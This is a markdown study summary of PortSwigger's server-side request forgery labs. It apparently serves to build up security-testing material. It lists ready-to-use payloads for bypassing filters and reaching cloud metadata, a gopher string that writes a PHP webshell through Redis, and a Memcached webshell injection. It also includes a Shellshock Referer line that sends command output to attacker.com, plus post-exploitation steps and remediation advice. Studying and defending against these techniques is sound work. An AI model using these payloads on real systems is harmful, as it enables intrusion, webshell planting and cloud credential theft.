# Server-Side Request Forgery (SSRF) — PortSwigger Research Summary

**Source:** PortSwigger Web Security Academy — SSRF (7 labs + learning path)
**Accessed:** 2026-12-03
**Classification:** PRIMARY (official training platform with reproducible labs)
**URL:** https://portswigger.net/web-security/ssrf

---

## Lab Inventory (7 Labs)

| # | Lab Title | Level | Key Technique | Category |
|---|---|---|---|---|
| 1 | Basic SSRF against the local server | Apprentice | `http://localhost/admin` | Basic |
| 2 | Basic SSRF against another back-end system | Apprentice | `http://backend/internal` | Basic |
| 3 | Blind SSRF with out-of-band detection | Practitioner | Referer header → Collaborator | Blind OOB |
| 4 | SSRF with blacklist-based input filter | Practitioner | Bypass `localhost`/`127.0.0.1` filter | Filter Bypass |
| 5 | SSRF with filter bypass via open redirection | Practitioner | `http://victim.com/redirect?url=http://internal` | Redirect Bypass |
| 6 | Blind SSRF with Shellshock exploitation | Expert | `() { :; }; curl attacker.com` via Referer | Blind OOB + RCE |
| 7 | SSRF with whitelist-based input filter | Expert | `http://allowed.com@internal` / DNS rebinding | Whitelist Bypass |

**Note:** Learning path mentions "7 labs" but shows 7 labs in the GitHub writeup. The learning path lists 23 steps but 7 actual labs.

---

## Technique Taxonomy

### 1. Basic SSRF
| Target | Payload | Context |
|---|---|---|
| Localhost | `http://localhost/admin` | Direct |
| Localhost (alt) | `http://127.0.0.1/admin` | IPv4 |
| Localhost (IPv6) | `http://[::1]/admin` | IPv6 |
| Localhost (hostname) | `http://localhost.localdomain/admin` | Hostname |
| Internal backend | `http://backend/internal` | Hostname |
| Internal backend (IP) | `http://192.168.1.10/internal` | Private IP |
| Cloud metadata (AWS) | `http://169.254.169.254/latest/meta-data/` | AWS IMDSv1 |
| Cloud metadata (AWS v2) | `http://169.254.169.254/latest/api/token` + headers | AWS IMDSv2 |
| Cloud metadata (GCP) | `http://metadata.google.internal/computeMetadata/v1/` | GCP |
| Cloud metadata (Azure) | `http://169.254.169.254/metadata/instance` | Azure |
| Docker metadata | `http://169.254.169.254/latest/meta-data/` | Docker |

### 2. Filter Bypass Techniques

#### Blacklist Bypass (localhost/127.0.0.1)
| Technique | Payload | Notes |
|---|---|---|
| Alternative IPs | `http://127.1/`, `http://127.0.0.2/`, `http://127.0.1.1/` | Decimal variations |
| IPv6 | `http://[::1]/`, `http://[::ffff:127.0.0.1]/` | IPv6 localhost |
| Hostname | `http://localhost.localdomain/`, `http://localtest.me/` | Resolves to 127.0.0.1 |
| Decimal IP | `http://2130706433/` | `127.0.0.1` as decimal |
| Hex IP | `http://0x7f000001/` | Hex notation |
| Octal IP | `http://0177.0.0.1/` | Octal notation |
| CIDR | `http://127.0.0.0/8` | Range |
| Subdomain | `http://127.0.0.1.nip.io/` | Resolves to 127.0.0.1 |
| Redirect | `http://victim.com/redirect?url=http://localhost/admin` | Via open redirect |

#### Whitelist Bypass
| Technique | Payload | Notes |
|---|---|---|
| Credential injection | `http://allowed.com@internal/` | Userinfo bypass |
| Subdomain | `http://internal.allowed.com/` | Subdomain of allowed |
| Path traversal | `http://allowed.com/../internal/` | Path confusion |
| Port manipulation | `http://allowed.com:80@internal/` | Port confusion |
| DNS rebinding | `http://rb.attacker.com/` → resolves to `127.0.0.1` | Time-based DNS |
| Subdomain of allowed | `http://internal.allowed.attacker.com/` | Attacker-controlled DNS |

#### Protocol Handlers
| Protocol | Payload | Use Case |
|---|---|---|
| `file://` | `file:///etc/passwd` | Local file read |
| `gopher://` | `gopher://127.0.0.1:6379/_*1%0d%0a$'...'` | Redis/RCE |
| `dict://` | `dict://127.0.0.1:11211/stat` | Memcached |
| `ldap://` | `ldap://127.0.0.1:389/` | LDAP injection |
| `tftp://` | `tftp://127.0.0.1/` | TFTP |
| `sftp://` | `sftp://127.0.0.1/` | SFTP |
| `ldaps://` | `ldaps://127.0.0.1:636/` | LDAPS |
| `http://` + `@` | `http://user:pass@internal@allowed.com/` | Credential confusion |

### 3. Blind SSRF Techniques

#### Out-of-Band (OAST)
| Technique | Payload | Detection |
|---|---|---|
| HTTP callback | `http://collaborator.com/` | HTTP request to Collaborator |
| DNS callback | `http://sub.collaborator.com/` | DNS lookup to Collaborator |
| SMTP callback | `smtp://collaborator.com:25/` | SMTP connection |
| DNS exfiltration | `http://data.collaborator.com/` | DNS subdomain exfiltration |

#### Blind SSRF via Referer/Header
- **Referer header** — Analytics software fetches Referer URL → inject Collaborator URL
- **User-Agent** — Some parsers fetch URLs in User-Agent
- **X-Forwarded-For** — Some proxies fetch URLs in header
- **Custom headers** — `X-Original-URL`, `X-Rewrite-URL`, `X-Original-Remote-Addr`

#### Time-Based Blind
- **Delay** — `http://internal:8080/` (slow/unresponsive port)
- **Conditional** — `CASE WHEN (SELECT ...) THEN pg_sleep(10)` via SQLi in SSRF parameter

### 4. Advanced SSRF Techniques

#### Cloud Metadata Exploitation
| Provider | Endpoint | Data |
|---|---|---|
| **AWS (IMDSv1)** | `http://169.254.169.254/latest/meta-data/` | IAM role, credentials, user-data |
| **AWS (IMDSv2)** | `PUT /latest/api/token` → `GET /latest/meta-data/` | Token required |
| **GCP** | `http://metadata.google.internal/computeMetadata/v1/` | Service account, project ID, SSH keys |
| **Azure** | `http://169.254.169.254/metadata/instance` | Managed identity, tokens |
| **DigitalOcean** | `http://169.254.169.254/metadata/v1/` | Droplet info, user-data |
| **Alibaba Cloud** | `http://100.100.100.200/latest/meta-data/` | Instance info, RAM role |

#### Internal Service Exploitation
| Service | Port | Exploitation |
|---|---|---|
| **Redis** | 6379 | `gopher://` protocol → `CONFIG SET dir /var/www/html` → webshell |
| **Memcached** | 11211 | `dict://` protocol → `set key 0 0 10\r\n<?php system($_GET['c']);?>` |
| **MongoDB** | 27017 | `mongodb://` protocol → auth bypass |
| **Elasticsearch** | 9200 | HTTP API → RCE via scripting |
| **Jenkins** | 8080 | `/script` endpoint → Groovy script execution |
| **Docker** | 2375/2376 | `unix:///var/run/docker.sock` → container escape |
| **Kubernetes** | 10250/10255 | Kubelet API → pod exec, secrets |
| **Etcd** | 2379 | `http://127.0.0.1:2379/v2/keys/` → cluster secrets |
| **Consul** | 8500 | `http://127.0.0.1:8500/v1/agent/services` → service mesh |

#### Protocol Smuggling (Gopher)
```
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$58%0d%0a<?php system($_GET['c']);?>%0d%0a$4%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$14%0d%0a/var/www/html%0d%0a$4%0d%0aset%0d%0a$3%0d%0adbfilename%0d%0a$9%0d%0ashell.php%0d%0a$7%0d%0asave%0d%0a
```
Redis RCE via SSRF → write webshell.

#### Shellshock via SSRF
```
Referer: () { :; }; curl http://attacker.com/$(whoami)
```
Bash CGI script executes command via `Referer` header.

### 5. Hidden Attack Surface

#### Partial URLs
- Application expects path only: `/api/fetch?url=/internal` → prepend `http://internal/`
- Relative paths: `../internal`, `./internal`, `/../internal`

#### URLs in Data Formats
- **JSON** — `{"url": "http://internal/admin"}`
- **XML** — `<url>http://internal/admin</url>` (XXE+SSRF)
- **CSV** — `url,http://internal/admin`
- **YAML** — `url: "http://internal/admin"`

#### Headers for SSRF
- **Referer** — Analytics fetches Referer
- **X-Forwarded-For** — Proxy fetches for geo-location
- **X-Original-URL** / **X-Rewrite-URL** — Rewrite modules
- **X-Forwarded-Host** — Virtual host routing
- **Host** — Virtual host confusion
- **Upgrade** — WebSocket upgrade to internal

### 6. SSRF via Other Vulnerabilities

#### XXE → SSRF
```xml
<!DOCTYPE foo [<!ENTITY % remote SYSTEM "http://internal/admin"> %remote;]>
```
XXE forces server to fetch internal URL.

#### PDF Generation → SSRF
- HTML-to-PDF converters (wkhtmltopdf, PrinceXML, PhantomJS) render HTML with `<img src="http://internal/admin">` or `<iframe src="http://internal/admin">`

#### SVG Upload → SSRF
```svg
<svg xmlns="http://www.w3.org/2000/svg">
  <image xlink:href="http://internal/admin" />
</svg>
```

#### Email/Document Parsing
- Outlook/Exchange parses `mailto:` links with `http://` URLs
- Document parsers (Word, PDF) fetch external resources

### 7. Bypass Techniques Reference

| Filter Type | Bypass Technique |
|---|---|
| **Blocklist: `localhost`** | `127.1`, `127.0.0.2`, `[::1]`, `localhost.localdomain`, `2130706433`, `0x7f000001` |
| **Blocklist: `127.0.0.1`** | `127.0.0.2`, `127.0.1.1`, `[::1]`, `0x7f000001`, `0177.0.0.1` |
| **Blocklist: private IPs** | `169.254.169.254` (metadata), IPv6 `::ffff:169.254.169.254` |
| **Allowlist: domain** | `allowed.com@internal`, `internal.allowed.com`, DNS rebinding |
| **Allowlist: IP** | `127.0.0.1` → `127.0.0.2`, `[::1]`, decimal/hex/octal |
| **Protocol restriction** | `file://`, `gopher://`, `dict://`, `ldap://`, `tftp://` |
| **Port restriction** | Non-standard ports (8080, 8000, 8443, 9000, 9090, 3000, 5000) |
| **Path validation** | `/../`, `./`, `//`, URL encoding, double encoding |
| **Host header** | `Host: internal` with `http://allowed.com/` |

### 8. SSRF Impact Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| SSRF → Cloud Metadata | SSRF | `169.254.169.254` → IAM credentials | Cloud account takeover |
| SSRF → Redis RCE | SSRF → `gopher://redis` | Write webshell | Server RCE |
| SSRF → Memcached RCE | SSRF → `dict://memcached` | Inject PHP webshell | Server RCE |
| SSRF → Shellshock | SSRF + CGI | `Referer: () { :; }; cmd` | Server RCE |
| SSRF → Internal Port Scan | SSRF | Port sweep 192.168.x.x | Network mapping |
| SSRF → Cloud Credentials | SSRF → Metadata | IAM role credentials | Cloud account takeover |
| SSRF → Internal API | SSRF → Internal REST | Admin endpoints | Privilege escalation |
| SSRF → XXE | SSRF + XML parser | `SYSTEM "http://internal"` | File read/SSRF |
| SSRF → PDF Generation | SSRF + PDF renderer | `<img src="http://internal">` | Internal screenshot |
| SSRF → SVG Upload | SSRF + SVG parser | `<image xlink:href="http://internal">` | Internal access |

---

## Detection Methodology

### Automated
1. **Parameter discovery** — Find all URL/file/endpoint parameters
2. **OAST injection** — Inject Collaborator payloads in all parameters
3. **Header injection** — Test Referer, X-Forwarded-For, X-Forwarded-Host, Host
4. **Data format testing** — JSON, XML, CSV, YAML, CSV with URL fields

### Manual
1. **Endpoint mapping** — Identify all fetch/URL parameters
2. **Network mapping** — Test localhost, private IPs, cloud metadata
5. **Filter analysis** — Determine blocklist/allowlist/protocol restrictions
6. **Blind detection** — Time-based, OAST, differential responses

---

## Exploitation Methodology

### Phase 1: Discovery
1. Enumerate all parameters accepting URLs/files/endpoints
2. Test basic SSRF: `http://localhost/`, `http://169.254.169.254/`
3. Test all HTTP methods (GET, POST, PUT, PATCH)

### Phase 2: Filter Analysis
1. Test blocklist bypasses (alt IPs, hostnames, encoding)
2. Test allowlist bypasses (credential injection, DNS rebinding)
3. Test protocol handlers (`file://`, `gopher://`, `dict://`)
4. Test open redirect chains

### Phase 3: Exploitation
1. **Basic** — Access internal endpoints, cloud metadata
2. **Blind OOB** — Collaborator callbacks via Referer/headers
3. **Protocol smuggling** — `gopher://` for Redis/Memcached RCE
4. **Advanced** — DNS rebinding, Shellshock, cloud metadata

### Phase 4: Post-Exploitation
1. Cloud credential extraction → cloud account access
2. Internal service enumeration → RCE via Redis/Memcached
3. Internal network mapping → lateral movement

---

## Validation Criteria

| Test | Pass Criteria |
|---|---|
| Basic SSRF | Response contains internal service content |
| Cloud Metadata | Response contains IAM credentials/instance data |
| Blind OOB | Collaborator receives HTTP/DNS callback |
| Filter Bypass | Blocked payload succeeds via bypass |
| Protocol Smuggling | `gopher://`/`dict://` triggers internal service action |
| Shellshock | Command executes on target via Referer/header |

---

## False Positive Reduction

| Scenario | Not a Vulnerability |
|---|---|
| External URL fetch works | Expected functionality |
| `localhost` resolves to external IP | DNS misconfiguration, not SSRF |
| OOB callback from unrelated service | Verify payload uniqueness |
| Error on invalid URL | Input validation, not SSRF |
| Redirect to external | Open redirect, not SSRF |

---

## Attack Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| SSRF → Cloud Credentials | SSRF → Metadata | IAM role credentials | Cloud account takeover |
| SSRF → Redis RCE | SSRF + gopher:// | Write webshell | Server RCE |
| SSRF → Memcached RCE | SSRF + dict:// | Inject webshell | Server RCE |
| SSRF → Shellshock | SSRF + CGI Referer | Command execution | Server RCE |
| SSRF → Internal Port Scan | SSRF | 192.168.x.x sweep | Network mapping |
| SSRF → Internal API | SSRF → Admin panel | Privileged actions | Privilege escalation |
| SSRF → XXE | SSRF + XML parser | `SYSTEM "http://internal"` | File read/SSRF |
| SSRF → PDF/SSRF | SSRF + PDF renderer | `<img src="http://internal">` | Internal screenshot |

---

## Remediation

| Layer | Control |
|---|---|
| **Architecture** | Deny-list for private IPs (RFC 1918, 169.254.169.254, ::1, fc00::/7) |
| **Allowlist** | Strict allowlist of permitted domains/IPs |
| **Network** | Egress firewall: block private/metadata IPs from app servers |
| **Protocol** | Allow only `http://` and `https://`; block `file://`, `gopher://`, `dict://`, `ldap://` |
| **Validation** | Parse URL, verify scheme/host/port against allowlist |
| **Redirects** | Disable follow redirects or validate final URL |
| **Headers** | Strip/validate `Referer`, `X-Forwarded-*`, `Host` from user input |
| **Cloud** | Use IMDSv2 (token required), restrict metadata access |

---

## References

1. PortSwigger Web Security Academy — SSRF (7 labs) — https://portswigger.net/web-security/ssrf
2. PortSwigger SSRF Learning Path — https://portswigger.net/web-security/learning-paths/ssrf-attacks
3. OWASP SSRF Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
4. Orange Tsai — "A New Era of SSRF" — https://blog.orange.tw/2017/07/a-new-era-of-ssrf.html
5. PayloadsAllTheThings SSRF — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery
6. Cloud Metadata Endpoints — https://github.com/kuriossum/Cloud-Metadata-Endpoints

---

## Evidence Gap Analysis

| Area | Covered | Gap |
|---|---|---|
| Basic SSRF | ✅ 2 labs | — |
| Filter Bypass (blacklist) | ✅ 1 lab | More techniques |
| Filter Bypass (whitelist) | ✅ 1 lab | DNS rebinding detail |
| Blind OOB | ✅ 1 lab | More headers |
| Blind Time | ❌ 0 labs | Need research |
| Shellshock | ✅ 1 lab | — |
| Cloud Metadata | ✅ Covered | AWS IMDSv2 detail |
| Redis/Memcached RCE | ✅ Covered | Gopher detail |
| DNS Rebinding | ✅ Mentioned | Detailed setup |
| PDF/SSRF | ❌ 0 labs | Need research |
| SVG/SSRF | ❌ 0 labs | Need research |
| XXE→SSRF | ❌ 0 labs | Need research |
| Partial URLs | ✅ Mentioned | More examples |
| URLs in Data Formats | ✅ Mentioned | JSON/XML/CSV detail |

---

## Next Steps for Skill Enhancement

1. Add `references/portswigger-ssrf-labs.md` with full lab walkthroughs
2. Add `payloads/ssrf-payloads.md` categorized by filter/bypass/cloud
3. Add `methodology/ssrf-testing-methodology.md` with step-by-step workflow
4. Add `chains/ssrf-chains.md` with documented attack chains
5. Add `payloads/ssrf-bypass-payloads.md` for filter evasion
6. Create `tests/ssrf-test-cases.md` with positive/negative test cases
6. Link HackerOne disclosed SSRF reports for real-world evidence
